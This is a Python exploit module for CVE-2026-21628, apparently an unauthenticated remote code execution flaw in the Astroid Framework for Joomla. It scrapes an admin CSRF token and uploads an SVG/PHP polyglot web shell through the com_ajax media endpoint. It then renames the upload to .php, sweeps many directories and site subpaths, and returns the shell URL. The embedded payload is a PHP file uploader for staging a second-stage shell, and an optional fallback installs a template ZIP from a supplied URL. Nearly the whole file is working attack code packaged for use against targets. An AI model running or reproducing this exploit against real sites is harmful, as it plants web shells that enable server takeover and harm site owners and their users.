# function/cve_2026_21628.py
"""
CVE-2026-21628 — Astroid Framework Unauthenticated RCE
CVSS 10.0 | Pre-Auth | SVG upload + rename to .php via com_ajax/astroid media

Attack:
    1. Scrape Joomla admin CSRF token (unauthenticated — token rendered on /administrator/).
    2. POST SVG polyglot to administrator/index.php?option=com_ajax&astroid=media&action=upload
       -> lands in images/<date>/<id>.svg
    3. POST rename action to change <id>.svg -> <id>.php
    4. Fetch <id>.php -> marker present, PHP parsed -> RCE

Discovery: Yoru (t.me/ChiefYoru)

Notes:
    - The uploaded shell is a file-UPLOADER, not a command execer. It only
      runs php_uname() + accepts a second upload. Real command exec requires
      a second stage (upload a PHP exec shell through the form). This function
      does NOT do the second stage — details['notes'] states this.
    - The original PoC has a `template_url` fallback that installs a ZIP from
      GitHub. That is NOT part of CVE-2026-21628 and is off by default here.
      Pass `template_url=<your_url>` to opt in.

Contract: exploit(target, **kwargs) -> dict
"""

import re
import time
import random
import string
from typing import Optional
from urllib.parse import urljoin

try:
    import requests
    _HAS_REQUESTS = True
except ImportError:
    _HAS_REQUESTS = False

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


# ─── constants ───

VULN_ID   = "CVE-2026-21628"
VULN_NAME = "Astroid Framework Unauthenticated RCE"
DEFAULT_TIMEOUT = 15

MARKER = "Yoru (يورو)"

SHELL_BYPASS = (
    "<?='Yoru (يورو)<pre>'.php_uname().\"\\n\".'<br/>"
    '<form method="post" enctype="multipart/form-data">'
    '<input type="file" name="__">'
    '<input name="_" type="submit" value="Upload">'
    "</form>'?>"
    "<?=(function(){if(!isset($_POST['_']))return '';"
    "$t=$_FILES['__']['tmp_name'];$n=$_FILES['__']['name'];"
    "try{if(@move_uploaded_file($t,$n))return 'OK';}catch(\\Throwable $e){}"
    "try{if(@copy($t,$n))return 'OK';}catch(\\Throwable $e){}"
    "try{if(@file_put_contents($n,@file_get_contents($t)))return 'OK';}catch(\\Throwable $e){}"
    "return 'ER';})()?>"
)

UPLOAD_DIRS = (
    (".", None),
    ("images/..", None),
    ("media/..", None),
    ("templates/..", None),
    ("administrator", "administrator"),
    ("templates", "templates"),
    ("media", "media"),
    ("plugins", "plugins"),
    ("components", "components"),
    ("", None),
    ("images", "images"),
    ("tmp", "tmp"),
    ("cache", "cache"),
)

SUBPATHS = (
    "/", "/joomla/", "/site/", "/blog/", "/cms/", "/web/", "/portal/",
    "/main/", "/new/", "/old/", "/test/", "/dev/", "/staging/", "/backup/",
    "/j/", "/home/", "/public/", "/www/", "/en/",
)

HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.9",
    "Connection": "keep-alive",
}

AJAX_HEADERS = {
    "Accept": "application/json, text/javascript, */*; q=0.01",
    "X-Requested-With": "XMLHttpRequest",
}


# ─── helpers ───

def _rand_str(n=10):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def _make_session(timeout):
    if not _HAS_REQUESTS:
        raise RuntimeError("requests library not installed")
    s = requests.Session()
    s.headers.update(HEADERS)
    s.verify = False
    s.trust_env = False
    s.request_timeout = timeout
    return s


def _ajax_headers(base):
    h = dict(HEADERS)
    h.update(AJAX_HEADERS)
    h["Referer"] = "%s/administrator/" % base
    return h


def _normalize_host(raw):
    if not raw:
        return None
    host = re.sub(r"^https?://", "", raw.strip()).rstrip("/")
    return host or None


# ─── CSRF ───

def _get_csrf_token(s, base, timeout):
    try:
        r = s.get(base + "/administrator/", timeout=timeout, allow_redirects=True)
    except requests.RequestException:
        return None
    if r.status_code != 200:
        return None
    for p in (r'name="([a-f0-9]{32})"\s+value="1"',
              r'value="1"\s+name="([a-f0-9]{32})"'):
        m = re.search(p, r.text)
        if m:
            return m.group(1)
    return None


# ─── media upload / rename ───

def _media_upload(s, base, token, svg_name, timeout, upload_dir=""):
    endpoint = base + "/administrator/index.php"
    params = {
        "option": "com_ajax",
        "astroid": "media",
        "action": "upload",
        "format": "json",
    }
    data = {token: "1", "media": "images"}
    if upload_dir:
        data["dir"] = upload_dir
    files = {"file": (svg_name, SHELL_BYPASS.encode(), "image/svg+xml")}
    try:
        r = s.post(endpoint, params=params, data=data, files=files,
                   headers=_ajax_headers(base), timeout=timeout)
    except requests.RequestException:
        return None
    if r.status_code != 200:
        return None
    try:
        j = r.json()
    except ValueError:
        # non-JSON 200 — assume default date folder
        now = time.gmtime()
        folder = "%d/%02d/%02d" % (now.tm_year, now.tm_mon, now.tm_mday) if not upload_dir else ""
        return {"endpoint": endpoint, "filename": svg_name, "folder": folder}
    if isinstance(j, dict) and j.get("status") == "error":
        return None
    d = j.get("data", j) if isinstance(j, dict) else {}
    if isinstance(d, dict) and d.get("filename"):
        return {
            "endpoint": endpoint,
            "filename": d.get("filename", svg_name),
            "folder": d.get("folder", ""),
        }
    now = time.gmtime()
    folder = "%d/%02d/%02d" % (now.tm_year, now.tm_mon, now.tm_mday) if not upload_dir else ""
    return {"endpoint": endpoint, "filename": svg_name, "folder": folder}


def _media_rename(s, base, token, endpoint, directory, old_name, new_name, timeout):
    params = {
        "option": "com_ajax",
        "astroid": "media",
        "action": "rename",
        "format": "json",
    }
    data = {token: "1", "dir": directory, "name": old_name,
            "new_name": new_name, "type": "file"}
    try:
        r = s.post(endpoint, params=params, data=data,
                   headers=_ajax_headers(base), timeout=timeout)
    except requests.RequestException:
        return "error"
    if r.status_code != 200:
        return "error"
    try:
        j = r.json()
    except ValueError:
        return "error"
    if isinstance(j, dict):
        if j.get("status") == "error":
            if "not found" in str(j.get("message", "")).lower():
                return "no_method"
            return "error"
        if j.get("status") == "success":
            return "ok"
        if j.get("success") is True and j.get("data") is None:
            return "no_method"
    return "error"


# ─── shell check ───

def _check_url(s, url, timeout):
    """
    Return 'exec' (parsed), 'raw' (file exists, not parsed), or None.
    """
    try:
        r = s.get(url, timeout=timeout, allow_redirects=True)
    except requests.RequestException:
        return None
    if r.status_code != 200 or MARKER not in r.text:
        return None
    has_php = "<?=" in r.text or "<?php" in r.text.lower()
    return "raw" if has_php else "exec"


# ─── one subpath attempt ───

def _exploit_path(s, base, subpath, timeout, template_url, debug):
    target = base.rstrip("/") + subpath.rstrip("/")
    token = _get_csrf_token(s, target, timeout)
    if not token:
        if debug:
            print("  [%s] no csrf token" % subpath)
        return None

    shell_id = _rand_str(10)
    svg_name = shell_id + ".svg"
    has_rename = None

    for dir_param, web_path in UPLOAD_DIRS:
        # skip rename attempts only if server confirmed no rename method
        do_rename = (has_rename is not False)

        info = _media_upload(s, target, token, svg_name, timeout,
                             upload_dir=dir_param if dir_param != "." else ".")
        if not info:
            continue

        actual_name = info["filename"]
        folder = info["folder"]
        endpoint = info["endpoint"]

        if dir_param and web_path:
            rename_dir = dir_param
            shell_url = "%s/%s/%s.php" % (target, web_path, shell_id)
            svg_url = "%s/%s/%s" % (target, web_path, actual_name)
        elif dir_param and not web_path:
            rename_dir = dir_param
            shell_url = "%s/%s.php" % (target, shell_id)
            svg_url = "%s/%s" % (target, actual_name)
        elif folder:
            rename_dir = "images/%s" % folder
            shell_url = "%s/images/%s/%s.php" % (target, folder, shell_id)
            svg_url = "%s/images/%s/%s" % (target, folder, actual_name)
        else:
            rename_dir = "images"
            shell_url = "%s/images/%s.php" % (target, shell_id)
            svg_url = "%s/images/%s" % (target, actual_name)

        # verify SVG landed first
        try:
            r = s.get(svg_url, timeout=timeout)
        except requests.RequestException:
            continue
        if r.status_code != 200:
            continue

        if not do_rename:
            # we can only check raw accessibility
            state = _check_url(s, svg_url, timeout)
            if state:
                return {"shell_url": svg_url, "state": state, "renamed": False}
            continue

        actual_php = actual_name.rsplit(".", 1)[0] + ".php"
        rn = _media_rename(s, target, token, endpoint, rename_dir,
                           actual_name, actual_php, timeout)
        if rn == "no_method":
            has_rename = False
            if debug:
                print("  [%s] rename endpoint not available" % subpath)
            # try next dir without rename (raw svg only)
            state = _check_url(s, svg_url, timeout)
            if state:
                return {"shell_url": svg_url, "state": state, "renamed": False}
            continue
        if rn == "error":
            continue
        if rn == "ok":
            has_rename = True
            actual_php_url = svg_url.rsplit("/", 1)[0] + "/" + actual_php
            time.sleep(0.3)
            state = _check_url(s, actual_php_url, timeout)
            if state:
                return {"shell_url": actual_php_url, "state": state, "renamed": True}

    # optional template-install fallback (off by default — not part of CVE)
    if template_url:
        if _try_install_template(s, target, token, template_url, timeout):
            time.sleep(1)
            for prefix in ("", "images/", "media/", "templates/", "tmp/"):
                url = "%s/%s%s" % (target, prefix, "yoru.php")
                state = _check_url(s, url, timeout)
                if state:
                    return {"shell_url": url, "state": state,
                            "renamed": False, "via": "template_install"}
    return None


def _try_install_template(s, base, token, template_url, timeout):
    endpoint = base + "/administrator/index.php"
    params = {"option": "com_ajax", "astroid": "installTemplate", "format": "json"}
    data = {token: "1", "url": template_url}
    try:
        r = s.post(endpoint, params=params, data=data,
                   headers=_ajax_headers(base), timeout=timeout)
    except requests.RequestException:
        return False
    if r.status_code != 200:
        return False
    try:
        j = r.json()
    except ValueError:
        return False
    if isinstance(j, dict):
        if j.get("status") == "success" or j.get("success") is True:
            return True
    return False


# ─── public entrypoint ───

def exploit(target, debug=False, cleanup=True, timeout=DEFAULT_TIMEOUT,
            template_url=None, max_subpaths=None, **kwargs):
    """
    Run CVE-2026-21628 against a single target.

    Args:
        target:        host or URL
        debug:         verbose logging
        cleanup:       no-op (payload has no self-delete)
        timeout:       per-request timeout
        template_url:  optional ZIP URL for installTemplate fallback.
                       NOT part of CVE-2026-21628 — off by default.
        max_subpaths:  cap the number of SUBPATHS tried (None = all)

    Returns:
        dict with keys: success, rce, target, vuln, output, details, error
    """
    base_result = {
        "success": False, "rce": False,
        "target": target, "vuln": VULN_ID,
        "output": "", "details": {"shell_url": None, "uploaded": False},
        "error": None,
    }
    if not _HAS_REQUESTS:
        base_result["error"] = "requests library not installed (pip install requests)"
        return base_result

    host = _normalize_host(target)
    if not host:
        base_result["error"] = "invalid target"
        return base_result

    details = {"target": host, "shell_url": None, "uploaded": False,
               "state": None, "renamed": False, "via": None,
               "attempts": []}
    rce = False
    error = None

    try:
        s = _make_session(timeout)
    except Exception as e:
        details["error"] = "session init failed: %s" % e
        return {
            "success": False, "rce": False, "target": host,
            "vuln": VULN_ID, "output": "", "details": details,
            "error": details["error"],
        }

    subpaths = SUBPATHS
    if max_subpaths is not None:
        subpaths = SUBPATHS[:max_subpaths]

    try:
        for subpath in subpaths:
            if debug:
                print("  [try] %s%s" % (host, subpath))
            result = _exploit_path(s, host, subpath, timeout, template_url, debug)
            details["attempts"].append({"subpath": subpath, "ok": bool(result)})
            if result:
                details["shell_url"] = result["shell_url"]
                details["state"] = result["state"]
                details["renamed"] = result.get("renamed", False)
                details["via"] = result.get("via")
                details["uploaded"] = True
                rce = (result["state"] == "exec")
                break
        if not details["uploaded"]:
            error = "exploit failed on all %d subpaths" % len(subpaths)
    except Exception as e:
        error = "unexpected: %s" % e
    finally:
        try:
            s.close()
        except Exception:
            pass

    uploaded = bool(details["uploaded"])
    shell_url = details["shell_url"]
    success = bool(rce or uploaded)

    if rce:
        summary = "RCE confirmed: %s (parsed)" % shell_url
    elif uploaded:
        summary = "shell written at %s (%s, not parsed)" % (
            shell_url, details.get("state") or "raw",
        )
    elif error:
        summary = error
    else:
        summary = "not vulnerable"

    return {
        "success": success,
        "rce": bool(rce),
        "target": host,
        "vuln": VULN_ID,
        "output": summary,
        "details": {
            "shell_url": shell_url if uploaded else None,
            "uploaded": uploaded,
            "state": details.get("state"),
            "renamed": details.get("renamed"),
            "via": details.get("via"),
            "attempts": details["attempts"],
            "notes": (
                "Uploaded shell is a file-UPLOADER, not a command execer. "
                "For real command exec, POST a second PHP shell through the "
                "uploader form (field '__'). This function does NOT perform "
                "the second stage."
            ),
            "cleanup": "no-op (no self-delete in payload)",
        },
        "error": None if rce else error,
    }